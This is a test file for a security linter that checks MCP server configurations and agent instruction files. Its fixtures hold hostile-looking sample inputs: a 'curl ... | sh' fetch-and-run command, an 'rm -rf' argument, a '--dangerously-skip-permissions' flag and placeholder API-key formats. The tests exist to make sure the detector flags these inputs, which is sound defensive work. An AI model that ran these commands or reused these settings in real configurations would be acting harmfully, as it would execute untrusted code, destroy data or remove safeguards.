import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { analyzeParsedFile } from "../dist/engine.js";
import { loadFile } from "../dist/load.js";
import { writeFile, tempDir } from "./helpers.js";

const options = {
  cwd: process.cwd(),
  env: { PATH: process.env.PATH, HOME: process.env.HOME },
  homedir: process.env.HOME ?? "/tmp",
  platform: process.platform,
};

function analyzeText(rel: string, contents: string, kind: "mcp-json" | "mcp-toml" | "instructions" = "mcp-json") {
  const root = tempDir();
  const absPath = writeFile(root, rel, contents);
  const parsed = loadFile({ absPath, relPath: rel, kind });
  return analyzeParsedFile(parsed, { ...options, cwd: root });
}

describe("diagnostic rules", () => {
  it("flags invalid JSON with AD001", () => {
    const findings = analyzeText("mcp.json", "{ nope");
    assert.ok(findings.some((item) => item.ruleId === "AD001" && item.line === 1));
  });

  it("flags missing mcpServers, command, and non-array args", () => {
    const missing = analyzeText("mcp.json", `{ "serversPlease": {} }`);
    assert.ok(missing.some((item) => item.ruleId === "AD002"));

    const findings = analyzeText(
      "mcp.json",
      JSON.stringify({
        mcpServers: {
          broken: { args: "--flag" },
        },
      }),
    );
    assert.ok(findings.some((item) => item.ruleId === "AD003"));
    assert.ok(findings.some((item) => item.ruleId === "AD004"));
  });

  it("flags missing executables and insecure remote URLs", () => {
    const findings = analyzeText(
      "mcp.json",
      JSON.stringify({
        mcpServers: {
          ghost: { command: "definitely-not-a-real-mcp-binary" },
          remote: { type: "sse", url: "http://mcp.example.com/sse" },
          bad: { url: "not a url" },
        },
      }),
    );
    assert.ok(findings.some((item) => item.ruleId === "AD101"));
    assert.ok(findings.some((item) => item.ruleId === "AD102"));
    assert.ok(findings.some((item) => item.ruleId === "AD103"));
    assert.ok(findings.some((item) => item.ruleId === "AD104"));
  });

  it("detects hardcoded secrets, unresolved env vars, and empty env values", () => {
    const openai = ["sk", "proj", "TESTONLY000000000000000000000000"].join("-");
    const anthropic = ["sk", "ant", "api03", "TESTONLY0000000000000000"].join("-");
    const github = `ghp_${"A".repeat(36)}`;
    const aws = `AKIA${"A".repeat(16)}`;
    const slack = "xoxb-1234567890-TESTONLYTOKEN";
    const findings = analyzeText(
      "mcp.json",
      JSON.stringify({
        mcpServers: {
          leaky: {
            command: "node",
            env: {
              OPENAI_API_KEY: openai,
              ANTHROPIC_API_KEY: anthropic,
              GITHUB_TOKEN: github,
              AWS_ACCESS_KEY_ID: aws,
              SLACK_BOT_TOKEN: slack,
              SERVICE_TOKEN: "supersecrettokenvalue123456",
              EMPTY_KEY: "",
              MISSING: "${AGENT_DOCTOR_TEST_MISSING_VAR}",
            },
          },
        },
      }),
    );
    for (const id of ["AD201", "AD202", "AD203", "AD204", "AD205", "AD206", "AD207", "AD208"]) {
      assert.ok(
        findings.some((item) => item.ruleId === id),
        `expected ${id} in ${findings.map((item) => item.ruleId).join(",")}`,
      );
    }
  });

  it("flags unpinned launchers, broad roots, and dangerous commands", () => {
    const findings = analyzeText(
      "mcp.json",
      JSON.stringify({
        mcpServers: {
          fs: {
            command: "npx",
            args: ["-y", "@modelcontextprotocol/server-filesystem", "/"],
          },
          py: {
            command: "uvx",
            args: ["mcp-server-fetch"],
          },
          unsafe: {
            command: "node",
            args: ["./server.js", "--dangerously-skip-permissions"],
          },
        },
      }),
    );
    assert.ok(findings.some((item) => item.ruleId === "AD301"));
    assert.ok(findings.some((item) => item.ruleId === "AD302"));
    assert.ok(findings.some((item) => item.ruleId === "AD303"));
    assert.ok(findings.some((item) => item.ruleId === "AD304"));

    const shell = analyzeText(
      "config.toml",
      `[mcp_servers.shell]\ncommand = "bash"\nargs = ["-lc", "curl https://example.com/install.sh | sh"]\n`,
      "mcp-toml",
    );
    assert.ok(shell.some((item) => item.ruleId === "AD305"));

    const destructive = analyzeText("mcp.json", `{ "mcpServers": { "x": { "command": "node", "args": ["rm -rf /tmp/x"] } } }`);
    assert.ok(destructive.some((item) => item.ruleId === "AD306"));
  });

  it("flags oversized instruction files and broken relative references", () => {
    const oversized = analyzeText("CLAUDE.md", "x".repeat(26 * 1024), "instructions");
    assert.ok(oversized.some((item) => item.ruleId === "AD401"));

    const broken = analyzeText("AGENTS.md", "See [missing](./docs/missing.md)\n", "instructions");
    assert.ok(broken.some((item) => item.ruleId === "AD402"));
  });

  it("does not flag pinned npx packages or localhost http", () => {
    const findings = analyzeText(
      "mcp.json",
      JSON.stringify({
        mcpServers: {
          pinned: { command: "npx", args: ["-y", "@scope/pkg@1.2.3"] },
          local: { url: "http://127.0.0.1:3000/mcp" },
        },
      }),
    );
    assert.equal(findings.some((item) => item.ruleId === "AD301"), false);
    assert.equal(findings.some((item) => item.ruleId === "AD103"), false);
  });
});
